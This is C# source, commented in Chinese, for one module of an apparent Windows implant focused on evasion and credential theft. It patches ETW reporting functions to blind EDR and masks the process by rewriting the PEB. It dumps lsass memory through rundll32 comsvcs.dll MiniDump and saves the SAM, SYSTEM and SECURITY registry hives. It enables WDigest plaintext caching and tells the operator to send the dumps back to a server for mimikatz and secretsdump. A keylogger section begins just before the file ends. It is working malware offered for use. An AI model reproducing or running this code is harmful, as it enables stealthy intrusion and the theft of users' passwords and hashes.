// YjEvasionCred.cs，对抗层第三批：检测对抗 / 凭据获取 / 账户与远程 / 杀软对抗
//
// 分工
//   YjEvasion.cs  = 启动期门禁 + 内存补丁 + 基础环境检测
//   YjEvasionDeep.cs = 深度反分析 / 持久化 / 痕迹清理 / 注入
//   YjEvasionCred.cs = 本文件：从「活着」到「拿走东西」
//                   ① ETW 全量静音 / PEB 三改
//                   ② lsass 转储 / SAM 转储 / WDigest / 键盘 / 剪贴板
//                   ③ 隐藏管理员 / RDP / token 窃取
//                   ④ 安全产品枚举 / 终止 / 关 Defender
//
// 需要管理员权限的动作先判 Evasion.IsElv()，不给就明确报错，不静默失败。
// 敏感字符串全部走 YjStringsCred.K* + Evasion.Dec()，产物里不留明文。
// 语言限制：csc 4.0 只到 C# 5，禁 async/await、字符串插值、nameof。

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public static partial class EvasionCred
    {
        // ============================================================ 助手 ==
        static string D(string b64) { return Evasion.Dec(b64); }

        static void Ok(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 0);
        }

        static void Bad(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 3);
        }

        static string A(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        static int I(Dictionary<string, object> a, string k, int dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToInt32(v); }
                catch (Exception) { return dflt; }
            }
            return dflt;
        }

        static bool B(Dictionary<string, object> a, string k, bool dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToBoolean(v); }
                catch (Exception) { return dflt; }
            }
            return dflt;
        }

        /// <summary>
        /// 定位 powershell.exe 的真实路径。
        /// 它不在 System32 根目录，而在 System32\WindowsPowerShell\v1.0\ 下，
        /// 直接拼 System32\powershell.exe 会报「系统找不到指定的文件」。
        /// 逐级回退：标准路径 → System32\WindowsPowerShell\v1.0 → 裸名靠 PATH。
        /// </summary>
        static string PsExe()
        {
            try
            {
                string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
                string p1 = Path.Combine(sys, @"WindowsPowerShell\v1.0\powershell.exe");
                if (File.Exists(p1)) return p1;
                string win = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
                string p2 = Path.Combine(win, @"System32\WindowsPowerShell\v1.0\powershell.exe");
                if (File.Exists(p2)) return p2;
                string p3 = Path.Combine(win, @"Sysnative\WindowsPowerShell\v1.0\powershell.exe");
                if (File.Exists(p3)) return p3;
            }
            catch (Exception) { }
            return "powershell.exe";
        }

        /// <summary>System32 下的可执行文件全路径（多数系统工具在这里）。</summary>
        static string SysExe(string name)
        {
            try
            {
                string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
                string p = Path.Combine(sys, name);
                if (File.Exists(p)) return p;
                string win = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
                p = Path.Combine(win, @"System32\" + name);
                if (File.Exists(p)) return p;
            }
            catch (Exception) { }
            return name;
        }

        // ======================================================= P/Invoke ==
        [DllImport("ntdll")]
        static extern int NtQueryInformationProcess(IntPtr h, int cls, byte[] buf,
                                                    int len, out int ret);

        [DllImport("ntdll")]
        static extern int NtUnmapViewOfSection(IntPtr hProc, IntPtr baseAddr);

        [DllImport("ntdll")]
        static extern int NtQuerySystemInformation(int cls, byte[] buf, int len, out int ret);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool CloseHandle(IntPtr h);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool TerminateProcess(IntPtr h, uint code);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr VirtualAllocEx(IntPtr proc, IntPtr addr, UIntPtr size,
                                            uint allocType, uint protect);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool WriteProcessMemory(IntPtr proc, IntPtr addr, byte[] buf,
                                              UIntPtr size, out UIntPtr written);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool ReadProcessMemory(IntPtr proc, IntPtr addr, byte[] buf,
                                             UIntPtr size, out UIntPtr read);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr CreateRemoteThread(IntPtr proc, IntPtr sa, UIntPtr stack,
                                                IntPtr start, IntPtr param,
                                                uint flags, out uint tid);

        [DllImport("kernel32", SetLastError = true)]
        static extern uint ResumeThread(IntPtr h);

        [DllImport("kernel32")]
        static extern uint WaitForSingleObject(IntPtr h, uint ms);

        [DllImport("kernel32")]
        static extern bool GetExitCodeThread(IntPtr h, out uint code);

        [DllImport("kernel32", CharSet = CharSet.Ansi)]
        static extern IntPtr GetModuleHandleA(string name);

        [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr GetProcAddress(IntPtr mod, string name);

        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CreateProcessW(string app, string cmd,
                                          IntPtr pa, IntPtr ta, bool inherit, uint flags,
                                          IntPtr env, string cwd,
                                          ref SI si, out PI pi);

        [DllImport("advapi32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CreateProcessAsUserW(IntPtr tok, string app, string cmd,
                                                IntPtr pa, IntPtr ta, bool inherit, uint flags,
                                                IntPtr env, string cwd,
                                                ref SI si, out PI pi);

        [DllImport("advapi32", SetLastError = true)]
        static extern bool OpenProcessToken(IntPtr proc, uint access, out IntPtr tok);

        [DllImport("advapi32", SetLastError = true)]
        static extern bool DuplicateTokenEx(IntPtr existing, uint access, IntPtr attrs,
                                            int impLevel, int tokType, out IntPtr newTok);

        [DllImport("advapi32", SetLastError = true, CharSet = CharSet.Ansi)]
        static extern bool LookupPrivilegeValueA(string sys, string name, out LUID luid);

        [DllImport("advapi32", SetLastError = true)]
        static extern bool AdjustTokenPrivileges(IntPtr tok, bool disableAll,
                                                 ref TP newState, int len,
                                                 IntPtr prev, IntPtr retLen);

        [DllImport("advapi32", SetLastError = true)]
        static extern bool ImpersonateLoggedOnUser(IntPtr tok);

        [DllImport("advapi32", SetLastError = true)]
        static extern bool RevertToSelf();

        [DllImport("user32")]
        static extern short GetAsyncKeyState(int vk);

        [DllImport("user32")]
        static extern bool GetKeyboardState(byte[] state);

        [DllImport("user32")]
        static extern uint MapVirtualKey(uint code, uint mapType);

        [DllImport("user32", CharSet = CharSet.Unicode)]
        static extern int ToUnicode(uint vk, uint scan, byte[] state,
                                    StringBuilder buf, int cc, uint flags);

        [DllImport("user32", CharSet = CharSet.Unicode)]
        static extern IntPtr GetForegroundWindow();

        [DllImport("user32", CharSet = CharSet.Unicode)]
        static extern int GetWindowTextW(IntPtr h, StringBuilder buf, int max);

        [DllImport("user32")]
        static extern bool OpenClipboard(IntPtr owner);

        [DllImport("user32")]
        static extern bool CloseClipboard();

        [DllImport("user32")]
        static extern IntPtr GetClipboardData(uint fmt);

        [DllImport("user32")]
        static extern bool IsClipboardFormatAvailable(uint fmt);

        [DllImport("kernel32")]
        static extern IntPtr GlobalLock(IntPtr h);

        [DllImport("kernel32")]
        static extern bool GlobalUnlock(IntPtr h);

        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern IntPtr CreateToolhelp32Snapshot(uint flags, uint pid);

        [StructLayout(LayoutKind.Sequential)]
        struct LUID { public uint Low; public int High; }

        [StructLayout(LayoutKind.Sequential)]
        struct TP
        {
            public uint Count;
            public LUID Luid;
            public uint Attr;
        }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct SI
        {
            public int cb;
            public IntPtr lpReserved;
            public IntPtr lpDesktop;
            public IntPtr lpTitle;
            public int dwX, dwY, dwXSize, dwYSize;
            public int dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
            public short wShowWindow, cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PI
        {
            public IntPtr hProcess, hThread;
            public int dwProcessId, dwThreadId;
        }

        // ============================================ ① ETW 全量静音 ==
        /// <summary>
        /// 把 ntdll / advapi32 里所有 ETW 上报入口一次性打死。
        ///
        /// 只 patch EtwEventWrite 不够：.NET 的 EventSource、Win32 的
        /// EventWriteString、内核转发的 EtwEventWriteFull/Ex 都是独立导出，
        /// EDR 只要有一条路径没被堵住，就能继续把「可疑 API 调用序列」送到
        /// 驱动层。
        ///
        /// 全部改成 xor eax,eax; ret（返回 STATUS_SUCCESS），调用方看到上报
        /// 成功，实际什么都没发生。
        /// </summary>
        public static string EtwAll()
        {
            var log = new StringBuilder();
            IntPtr ntdll = GetModuleHandleA(D(YjStringsCred.K34));    // ntdll
            IntPtr adv = GetModuleHandleA(D(YjStringsCred.K33));      // advapi32
            if (ntdll == IntPtr.Zero) return "拿不到 ntdll 句柄";

            byte[] ret0 = { 0x33, 0xC0, 0xC3 };                     // xor eax,eax; ret

            // ntdll 侧：EtwEventWrite / Full / Ex / String / NtTraceEvent
            string[] ntdllFns = {
                D(YjStringsCred.K72),   // EtwEventWrite
                D(YjStringsCred.K79),   // EtwEventWriteFull
                D(YjStringsCred.K80),   // EtwEventWriteEx
                D(YjStringsCred.K81),   // EtwEventWriteString
                D(YjStringsCred.K82),   // NtTraceEvent
            };
            foreach (string fn in ntdllFns)
            {
                IntPtr p = GetProcAddress(ntdll, fn);
                if (p == IntPtr.Zero) { log.AppendLine("  " + fn + " : 不存在（跳过）"); continue; }
                log.AppendLine("  " + fn + " : " + (Evasion.Write(p, ret0) ? "已静音" : "patch 失败"));
            }

            // advapi32 侧：EventRegister / EventWrite / EventWriteString 等
            if (adv != IntPtr.Zero)
            {
                string[] advFns = { "EventRegister", "EventWrite", "EventWriteString",
                                    "EventWriteTransfer", "EventSetInformation",
                                    "EventUnregister" };
                foreach (string fn in advFns)
                {
                    IntPtr p = GetProcAddress(adv, fn);
                    if (p == IntPtr.Zero) continue;
                    log.AppendLine("  advapi32!" + fn + " : " +
                        (Evasion.Write(p, ret0) ? "已静音" : "patch 失败"));
                }
            }

            // .NET 自己的 EventSource 走 advapi32!EventWrite，上面已覆盖。
            log.AppendLine("  .NET EventSource : 已随 advapi32!EventWrite 一并静音");

            log.AppendLine();
            log.AppendLine("说明：内核态 ETW（TI / 驱动回调）不在本命令范围，");
            log.AppendLine("      那部分只能靠 strip 驱动或 unload 驱动解决。");
            return log.ToString().Trim();
        }

        // ========================================== ② PEB 三改（伪装） ==
        /// <summary>
        /// 改写本进程 PEB 里的两个字段：ImagePathName（进程从哪来，Process
        /// Hacker 的 Path 列）与 CommandLine（带什么参数）。进程名本身由 masq
        /// 改名解决。
        ///
        /// 任务管理器、Process Hacker、wmic process、Get-CimInstance 读的都是
        /// PEB，不是内核里的 EPROCESS.ImageFileName，所以改完 PEB 之后用户态
        /// 所有看进程的工具都显示假信息，而进程仍在正常干活。
        ///
        /// 局限：内核驱动（EDR）走 EPROCESS 链，看得到真名。这招骗人，不骗内核。
        /// </summary>
        public static string PebMask(string fakeCmd, string fakePath)
        {
            var log = new StringBuilder();
            try
            {
                // ProcessBasicInformation = 0
                // PROCESS_BASIC_INFORMATION 布局（x64）：
                //   +0  NTSTATUS ExitStatus   （4 字节，后 4 字节对齐填充）
                //   +8  PPEB PebBaseAddress
                //   +16 ULONG_PTR AffinityMask
                // 读偏移 0 会拿到 ExitStatus（通常为 0），再当指针用必然 AV。
                byte[] pbi = new byte[48];
                int ret;
                int st = NtQueryInformationProcess(Process.GetCurrentProcess().Handle, 0,
                                                   pbi, pbi.Length, out ret);
                if (st != 0) return "NtQueryInformationProcess 失败: 0x" + st.ToString("X8");

                IntPtr peb = Marshal.ReadIntPtr(pbi, 8);
                if (peb == IntPtr.Zero) return "拿不到 PEB 地址";
                log.AppendLine("PEB = 0x" + peb.ToString("X"));

                // x64: PEB->ProcessParameters @ 0x20
                IntPtr pp = Marshal.ReadIntPtr(peb, 0x20);
                if (pp == IntPtr.Zero) return "拿不到 ProcessParameters";
                log.AppendLine("ProcessParameters = 0x" + pp.ToString("X"));

                // RTL_USER_PROCESS_PARAMETERS
                //   +0x60 ImagePathName (UNICODE_STRING)
                //   +0x70 CommandLine   (UNICODE_STRING)
                if (fakePath != null && fakePath.Length > 0)
                    log.AppendLine("ImagePathName : " + SetUnicodeString(pp, 0x60, fakePath));
                if (fakeCmd != null && fakeCmd.Length > 0)
                    log.AppendLine("CommandLine   : " + SetUnicodeString(pp, 0x70, fakeCmd));

                log.AppendLine();
                log.AppendLine("现在用 tasklist / Process Hacker 看，显示的是假信息；");
                log.AppendLine("进程实际路径没变，功能不受影响。");
            }
            catch (Exception ex)
            {
                return "PEB 改写失败: " + ex.GetType().Name + ": " + ex.Message;
            }
            return log.ToString().Trim();
        }

        /// <summary>就地改写一个 UNICODE_STRING。新串必须不超过原 MaximumLength。</summary>
        static string SetUnicodeString(IntPtr basePtr, int off, string value)
        {
            try
            {
                int len = (ushort)Marshal.ReadInt16(basePtr, off);
                int max = (ushort)Marshal.ReadInt16(basePtr, off + 2);
                IntPtr buf = Marshal.ReadIntPtr(basePtr, off + 8);
                if (buf == IntPtr.Zero) return "Buffer 为空";

                byte[] data = Encoding.Unicode.GetBytes(value);
                if (data.Length > max)
                    return "太长（" + (data.Length / 2) + " 字符 > 上限 " +
                           (max / 2) + " 字符）";

                Marshal.Copy(data, 0, buf, data.Length);
                Marshal.WriteInt16(basePtr, off, unchecked((short)data.Length));
                return "→ \"" + value + "\"（原长 " + (len / 2) + " 字符）";
            }
            catch (Exception ex) { return "写失败: " + ex.Message; }
        }

        // ============================================ ③ lsass 内存转储 ==
        /// <summary>
        /// 通过 comsvcs.dll 的 MiniDump 导出函数转储 lsass 内存。
        ///
        /// 不用 procdump / Mimikatz：那两个是杀软特征库里的头号常客，落地即被
        /// 删。comsvcs.dll 是系统自带组件，rundll32 调用它的 MiniDump 导出，
        /// 命令行看起来像正常运维操作。
        ///
        /// 前置条件：管理员 + SeDebugPrivilege。
        /// 后续：把 dmp 用 download 拉回服务端，本地离线解：
        ///       sekurlsa::minidump xxx.dmp / sekurlsa::logonpasswords
        /// </summary>
        public static string LsassDump(string outPath)
        {
            if (!Evasion.IsElv()) return "需要管理员权限（lsass 受 PPL 保护，普通用户打不开）";

            var log = new StringBuilder();
            EnablePriv("SeDebugPrivilege");

            int pid = FindPidByName(D(YjStringsCred.K08));       // lsass.exe
            if (pid <= 0) return "找不到 lsass.exe 进程";
            log.AppendLine("lsass.exe pid = " + pid);

            if (outPath == null || outPath.Length == 0)
                outPath = Path.Combine(Path.GetTempPath(),
                                       D(YjStringsCred.K173) + "_" + DateTime.Now.ToString("HHmmss") + ".dmp");

            string sysDir = Environment.GetFolderPath(Environment.SpecialFolder.System);
            string comsvcs = Path.Combine(sysDir, D(YjStringsCred.K09));   // comsvcs.dll
            if (!File.Exists(comsvcs))
                return "找不到 comsvcs.dll（" + comsvcs + "），本机可能被裁剪过组件";

            // rundll32 comsvcs.dll,MiniDump <pid> <path> full
            string args = comsvcs + ",MiniDump " + pid + " " + outPath + " full";
            log.AppendLine("执行: rundll32.exe " + args);
            string cap = Util.RunCapture(SysExe(D(YjStringsCred.K102)), args, 60000);
            if (cap.Trim().Length > 0) log.AppendLine("输出: " + cap.Trim());

            // 等一会儿让 dump 落盘
            for (int i = 0; i < 30; i++)
            {
                if (File.Exists(outPath)) break;
                Thread.Sleep(500);
            }

            if (!File.Exists(outPath))
            {
                log.AppendLine();
                log.AppendLine("转储文件未生成。常见原因：");
                log.AppendLine("  ① lsass 被 PPL 保护（Win8.1+ 默认），需要 mimidrv 或 PPLdump 先卸保护");
                log.AppendLine("  ② 杀软拦截了 rundll32 加载 comsvcs 的行为");
                return log.ToString().Trim();
            }

            var fi = new FileInfo(outPath);
            log.AppendLine();
            log.AppendLine("转储成功: " + outPath);
            log.AppendLine("大小: " + (fi.Length / 1024 / 1024) + " MB");
            log.AppendLine();
            log.AppendLine("下一步（本地离线解析，不碰目标机）:");
            log.AppendLine("  mimikatz # sekurlsa::minidump " + Path.GetFileName(outPath));
            log.AppendLine("  mimikatz # sekurlsa::logonpasswords");
            log.AppendLine();
            log.AppendLine("或用 download path=" + outPath + " 拉回服务端。");
            return log.ToString().Trim();
        }

        // ================================================ ④ SAM 注册表转储 ==
        /// <summary>
        /// reg save 三个 hive（SAM / SYSTEM / SECURITY）。
        ///
        /// 相比 lsass 转储：不碰 lsass，不触发 PPL 保护；落地的是注册表文件而
        /// 不是内存镜像，体积小；离线用 secretsdump.py 一条命令出所有本地账户
        /// NTLM 哈希。
        ///
        /// 缺点：只拿本地账户，拿不到已登录用户的明文凭据；需要 SYSTEM 权限
        /// （管理员 + SeBackupPrivilege 也行）。
        /// </summary>
        public static string SamDump(string outDir)
        {
            if (!Evasion.IsElv()) return "需要管理员权限（SAM 键受系统保护）";

            var log = new StringBuilder();
            EnablePriv("SeBackupPrivilege");

            if (outDir == null || outDir.Length == 0)
                outDir = Path.Combine(Path.GetTempPath(), D(YjStringsCred.K173));
            try { Directory.CreateDirectory(outDir); }
            catch (Exception ex) { return "建目录失败: " + ex.Message; }

            string[] hives = { "SAM", "SYSTEM", "SECURITY" };
            foreach (string h in hives)
            {
                string dst = Path.Combine(outDir, h.ToLowerInvariant() + ".hiv");
                string cap = Util.RunCapture(SysExe(D(YjStringsCred.K53)),
                    "save HKLM\\" + h + " " + dst + " /y", 30000);
                if (File.Exists(dst))
                {
                    var fi = new FileInfo(dst);
                    log.AppendLine("  " + h + " → " + dst + "  (" + (fi.Length / 1024) + " KB)");
                }
                else
                {
                    log.AppendLine("  " + h + " 失败" +
                                   (cap.Trim().Length > 0 ? "：" + cap.Trim() : ""));
                }
            }

            log.AppendLine();
            log.AppendLine("下一步（本地离线解析）:");
            log.AppendLine("  secretsdump.py -sam sam.hiv -system system.hiv -security security.hiv LOCAL");
            log.AppendLine("或用 download path=" + outDir + " 把目录拉回服务端。");
            return log.ToString().Trim();
        }

        // ================================================= ⑤ WDigest 明文 ==
        /// <summary>
        /// 打开 WDigest 的 UseLogonCredential，让 lsass 重新缓存明文口令。
        ///
        /// Win8.1 / Server 2012R2 之后微软默认关闭（=0），lsass 只存 NTLM 哈希。
        /// 改回 1 之后，下一次有人在这台机器上交互登录，lsass 就会把明文口令
        /// 留在内存里，此时再 dump lsass 就能拿到明文。
        ///
        /// 改完必须有人重新登录才生效（锁屏解锁也算）；已登录的会话不会回溯。
        /// </summary>
        public static string Wdigest(bool enable)
        {
            if (!Evasion.IsElv()) return "需要管理员权限";
            try
            {
                using (RegistryKey k = Registry.LocalMachine.CreateSubKey(
                    D(YjStringsCred.K109)))
                {
                    if (k == null) return "打不开 WDigest 注册表键";
                    k.SetValue(D(YjStringsCred.K90), enable ? 1 : 0, RegistryValueKind.DWord);
                }
                var sb = new StringBuilder();
                sb.AppendLine("WDigest\\UseLogonCredential = " + (enable ? "1" : "0"));
                if (enable)
                {
                    sb.AppendLine();
                    sb.AppendLine("已开启明文凭据缓存。生效条件：");
                    sb.AppendLine("  * 需要目标用户重新登录（注销 / 锁屏解锁 / 重启）");
                    sb.AppendLine("  * 之后用 lsassdump 转储，就能解出明文口令");
                    sb.AppendLine();
                    sb.AppendLine("建议配合：lock（锁屏）→ 等用户解锁 → lsassdump");
                }
                else
                {
                    sb.AppendLine("已恢复默认（只存哈希，不存明文）。");
                }
                return sb.ToString().Trim();
            }
            catch (Exception ex) { return "写注册表失败: " + ex.Message; }
        }

        // ==================================================== ⑥ 键盘记录 ==
        /// <summary>
        /// 轮询式键盘记录。
        ///
        /// 不用 SetWindowsHookEx：全局钩子需要注入 DLL 到所有进程，动作大、易
        /// 被 EDR 拦。GetAsyncKeyState 轮询是本进程内调用，无注入、无 hook，
        /// 代价是可能漏掉极快的按键（&lt;15ms）。
        ///
        /// 输出格式：按窗口标题分段落，Shift/CapsLock 正确换算大小写。
        /// </summary>
    }
}
